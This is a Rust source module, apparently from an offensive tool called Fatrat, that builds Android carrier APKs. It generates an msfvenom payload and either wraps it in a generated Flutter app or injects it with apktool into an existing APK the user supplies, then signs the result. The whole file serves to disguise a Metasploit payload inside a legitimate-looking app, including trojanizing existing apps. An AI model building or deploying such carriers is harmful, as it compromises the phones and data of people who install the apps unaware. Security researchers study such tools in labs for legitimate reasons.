use std::path::{Path, PathBuf};

use crate::apktool;
use crate::config::RunContext;
use crate::error::FatratError;
use crate::flutter::{self, Abi};
use crate::msfvenom::{self, Artifact};
use crate::spec::{PayloadSpec, RouteId};

pub use crate::apkverify::{
    check_alignment, check_badging, check_badging_sdk, check_payload, check_signature, fingerprint,
    keytool_digest, sha256_hex, sign_apk, sign_apk_min,
};

pub const DEFAULT_ORG: &str = "com.lab";
pub const DEFAULT_PROJECT: &str = "carrier";

#[derive(Clone, Copy, Debug, PartialEq, Eq, clap::ValueEnum)]
#[value(rename_all = "kebab-case")]
pub enum Via {
    Flutter,
    Apktool,
}

#[derive(Clone)]
pub struct KeystoreRef {
    pub path: PathBuf,
    pub alias: String,
    pub store_pass: String,
    pub key_pass: String,
}

impl std::fmt::Debug for KeystoreRef {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("KeystoreRef")
            .field("path", &self.path)
            .field("alias", &self.alias)
            .finish_non_exhaustive()
    }
}

impl KeystoreRef {
    pub fn validate(&self) -> Result<(), FatratError> {
        if !self.path.is_absolute() {
            return Err(spec_err(
                "/keystore/path",
                &self.path.display().to_string(),
                "must be an absolute path",
            ));
        }
        if self
            .path
            .as_os_str()
            .as_encoded_bytes()
            .iter()
            .any(|b| b.is_ascii_whitespace() || *b == 0)
        {
            return Err(spec_err(
                "/keystore/path",
                "[invalid path]",
                "whitespace and NUL are forbidden",
            ));
        }
        safe_identifier(&self.alias, "/keystore/alias")?;
        if self.store_pass.contains(['\n', '\r', '\0'])
            || self.key_pass.contains(['\n', '\r', '\0'])
        {
            return Err(spec_err(
                "/keystore/pass",
                "[redacted]",
                "control characters",
            ));
        }
        Ok(())
    }
}

#[derive(Clone, Debug)]
pub struct CarrierSpec {
    pub project_name: String,
    pub org: String,
    pub package: String,
    pub abi: Abi,
    pub keystore: KeystoreRef,
}

impl CarrierSpec {
    pub fn validate(&self) -> Result<(), FatratError> {
        safe_identifier(&self.project_name, "/project_name")?;
        safe_identifier(&self.org, "/org")?;
        safe_identifier(&self.package, "/package")?;
        self.keystore.validate()
    }

    pub fn kotlin_path(&self) -> String {
        format!("{}/{}", self.org.replace('.', "/"), self.project_name)
    }
}

/// Facade of the APK route: generates the payload, wraps it in the Flutter
/// carrier and publishes the signed APK.
pub async fn build_carrier(
    ctx: &RunContext,
    spec: &PayloadSpec,
    via: Via,
    keystore: KeystoreRef,
) -> Result<Artifact, FatratError> {
    build_carrier_with_input(ctx, spec, via, keystore, None).await
}

/// Same as `build_carrier`, but the apktool route gets the APK to inject into.
pub async fn build_carrier_with_input(
    ctx: &RunContext,
    spec: &PayloadSpec,
    via: Via,
    keystore: KeystoreRef,
    input_apk: Option<&Path>,
) -> Result<Artifact, FatratError> {
    match via {
        Via::Flutter => {
            if let Some(input) = input_apk {
                return Err(FatratError::Spec {
                    field: "/input".into(),
                    value: input.display().to_string(),
                    reason: "--input only applies to `--via apktool`".into(),
                });
            }
            build_flutter(ctx, spec, keystore).await
        }
        Via::Apktool => match input_apk {
            Some(input) => build_apktool(ctx, spec, keystore, input).await,
            None => Err(FatratError::Spec {
                field: "/input".into(),
                value: "apktool".into(),
                reason: "the apktool route requires --input <apk>: the APK to inject into".into(),
            }),
        },
    }
}

/// Injects the payload into an existing APK and publishes the signed result.
pub async fn build_apktool(
    ctx: &RunContext,
    spec: &PayloadSpec,
    keystore: KeystoreRef,
    input_apk: &Path,
) -> Result<Artifact, FatratError> {
    apktool::build(ctx, spec, keystore, input_apk).await
}

async fn build_flutter(
    ctx: &RunContext,
    spec: &PayloadSpec,
    keystore: KeystoreRef,
) -> Result<Artifact, FatratError> {
    if spec.route != RouteId::AndroidApkRaw {
        return Err(FatratError::Spec {
            field: "/route".into(),
            value: spec.route.name().into(),
            reason: "the APK carrier only accepts the android_apk_raw route".into(),
        });
    }
    keystore.validate()?;
    let payload = msfvenom::generate(ctx, spec, false).await?;
    let package = format!("{DEFAULT_ORG}.{DEFAULT_PROJECT}");
    let carrier = CarrierSpec {
        project_name: DEFAULT_PROJECT.into(),
        org: DEFAULT_ORG.into(),
        package,
        abi: Abi::Arm64V8a,
        keystore,
    };
    let project = flutter::generate_project(ctx, &carrier, &payload.path, ctx.tempdir.path())?;
    let apk = flutter::build_apk(ctx, &project).await?;
    drop(project);
    flutter::sign_and_verify(
        ctx,
        &apk,
        &carrier.keystore,
        &payload.path,
        &carrier.package,
    )
    .await
}

fn safe_identifier(value: &str, field: &str) -> Result<(), FatratError> {
    let bad = |reason: &str| spec_err(field, value, reason);
    if value.is_empty() || value.len() > 255 {
        return Err(bad("length must be 1..=255"));
    }
    if value.starts_with('-') || value.contains("..") {
        return Err(bad("leading dash or `..` (argument injection)"));
    }
    if !value
        .bytes()
        .all(|b| b.is_ascii_alphanumeric() || b"._-".contains(&b))
    {
        return Err(bad("only [A-Za-z0-9._-] allowed"));
    }
    Ok(())
}

fn spec_err(field: &str, value: &str, reason: &str) -> FatratError {
    FatratError::Spec {
        field: field.into(),
        value: value.into(),
        reason: reason.into(),
    }
}
